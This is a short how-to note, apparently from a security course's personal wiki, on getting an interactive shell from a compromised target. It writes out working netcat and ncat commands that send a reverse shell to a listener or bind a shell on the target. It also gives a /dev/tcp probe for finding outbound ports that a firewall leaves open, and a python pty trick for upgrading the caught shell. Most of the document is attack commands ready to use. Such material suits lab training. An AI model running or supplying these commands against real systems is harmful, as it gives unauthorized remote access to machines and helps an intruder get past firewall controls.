# How to Set Up a Reverse or Bind Shell

> [!NOTE]
> **Goal**
> Get an interactive [[Reverse Shell]] from a target back to a listener — and know what to do when a firewall blocks the direction you tried first.

## Reverse shell (target dials out to you)

On your listener (e.g. the jump host):

```bash
nc -lvnp <port>
```

On the target, once you have any form of command execution:

```bash
nc <listener-ip> <port> -e /bin/bash
```

## When it fails: check for egress filtering

A reverse shell only works if the target's *outbound* connection actually reaches you. If the target's firewall permits only inbound port 22, an arbitrary outbound port can time out silently in both directions. Diagnose it from the target:

```bash
timeout 5 bash -c 'echo > /dev/tcp/<listener-ip>/22' && echo OPEN || echo BLOCKED
```

Run this against a few candidate ports to find one that reports `OPEN` — well-known ports like 80, 443, and 8080 are frequently left open by egress policy even when everything else is blocked.

## Bind shell (target listens, you connect)

When outbound is blocked but inbound to an already-open port works, flip the direction instead. On the **target**:

```bash
ncat -lvnp <port> -e /bin/bash
```

From the **attacker/jump-host side**:

```bash
ncat <target-ip> <port>
```

> [!TIP]
> **`-e` only works with `ncat`**
> `-e` (execute-on-connect) goes on whichever side is running the shell. `ncat` (bundled with nmap) supports `-e`; the plain OpenBSD `nc` does not — check which variant you actually have.

## Upgrading a caught shell to a real TTY

A raw reverse/bind shell typically has no TTY — `Ctrl-C` kills the whole session, and there's no tab-completion. Upgrade it once you're in:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

## See also

- [[Reverse Shell]] · [[netcat]] · [[Jump Host]]
- Labs: [[Lab 01 - Linux Command Line and Living off the Land]] · [[Lab 03 - Web App, SQL Injection and Reverse Shell]]
